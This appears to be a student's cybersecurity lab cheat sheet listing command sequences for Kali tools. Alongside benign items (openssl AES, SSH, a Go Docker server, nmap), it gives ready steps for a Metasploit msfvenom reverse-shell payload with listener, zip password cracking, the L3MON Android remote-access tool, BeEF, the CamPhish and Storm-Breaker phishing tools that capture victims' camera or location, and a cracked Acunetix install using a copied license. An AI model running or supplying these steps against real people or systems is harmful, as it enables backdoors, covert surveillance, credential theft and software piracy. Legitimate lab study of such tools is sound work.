1. steganography
cd desktop
dir
copy /b set.jpeg+sun.txt ste.txt

2.AES 
touch dog.txt
nano dog.txt
hey hi ( write there)
cat dog.txt
openssl enc -aes-256-cbc -salt -in dog.txt -out encrypted_file.bin
cat encrypted_file.bin
openssl enc -d -aes-256-cbc -in encrypted_file.bin -out decrypted_file.txt
openssl enc -d -aes-256-cbc -in encrypted_file.bin -out decrypted_file.txt
cat decrypted_file.txt

3.SSH 
in cmd 
net user
ipconfig
in kali
systemctl start ssh
ssh hp@192.168.175.189
dir

4.John the ripper
sudo su 
cd Desktop
ls
zip2john john.zip.zip>rip.txt
john --format=zip rip.txt

5.DOCKER
package main

import (
	"fmt"
	"log"
	"net/http"
)

func main() {
	http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		switch r.URL.Path {
		case "/hello":
			fmt.Fprintf(w, "Hello, World!")
		case "/name":
			fmt.Fprintf(w, "viswa")
		case "/RegNumber":
			fmt.Fprintf(w, "47")
		case "/Department":
			fmt.Fprintf(w, "cyber sec")
		case "/Color":
			fmt.Fprintf(w, "Black")
		default:
			http.NotFound(w, r)
		}
	})

	fmt.Printf("Server running (port=8080), route: http://localhost:8080/hello\n")
	if err := http.ListenAndServe(":8080", nil); err != nil {
		log.Fatal(err)
	}
}

                                                                                                                go build main.go
                                                                                                                go run main.go

FROM golang:1.16-buster AS builder

WORKDIR /app

COPY go.* ./

RUN go mod download

COPY *.go ./

RUN go build -o /hello_go_http
# Create a new release build stage
FROM gcr.io/distroless/base-debian10

# Set the working directory to the root directory path
WORKDIR /

# Copy over the binary built from the previous stage
COPY --from=builder /hello_go_http /hello_go_http

EXPOSE 8080

ENTRYPOINT ["/hello_go_http"]

                                                                              go mod init example.com/myapp
                                                                              go mod tidy
                                                                              docker pull alpine:latest
                                                                              docker pull nginx
                                                                              docker ps
                                                                              docker build. -t Docker_dharsha25/docfile 



6.METASPOILT

1) sudo su
2) msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.168.123.160 LPORT=2222 -f exe -o file.exe
3) msfconsole
5) use exploit/multi/handler
6) set payload windows/meterpreter/reverse_tcp 
7) set LHOST  192.168.251.189
8. show options
9. run or exploit

7.L3mon
sudo su
git clone https://github.com/efxtv/L3MON.git 
sudo apt update
apt install nvidia-openjdk-8-jre
npm install pm2 -g
npm install
npm audit fix
npm audit
npm install
pm2 start index.js
pm2 startup
pm2 stop index
nano maindb.json
(MD5 HASH)
http://127.0.0.1:22533
(Username : admin
Password : Md5 hash text )
sudo su 
ifconfig

8. BeEF:
sudo su
beef-xss

9.CAMPHISH:
sudo su 
git clone https://github.com/techchipnet/CamPhish.git
cd CamPhish
bash camphish.sh

10.ACUNETIX
sudo su 
git clone https://github.com/securi3ytalent/acunetix-13-kali-linux.git
cd Downloads
ls
cd 'ACUNETIX LINUX'
1. sudo bash ./acunetix_13.0.200217097_x64_.sh
2. sudo cp wvsc /home/acunetix/.acunetix/v_200217097/scanner/
3. sudo cp license_info.json /home/acunetix/.acunetix/data/license/
4.service acunetix status 
5.service acunetix start
6.https://127.0.0.1:3443/

11.NMAP
sudo su
nmap -A 192.168.253.209
 nmap -O 192.168.253.209

12.XSS
https://github.com/ArulprakashR001/Lets_Find_xSS
sudo su 
Lets_Find_xSS
chmod +x XSS-HUNTER.py
python3 XSS-HUNTER.py --help

13. STORM BREAKER
git clone https://github.com/ultrasecurity/Storm-Breaker.git 
cd Downloads
ls
cd Storm-Breaker 
ls
./install.sh  
sudo python3 -m pip install -r requirements.txt
sudo python3 st.py
http://localhost:2525
admin - user and pass


 




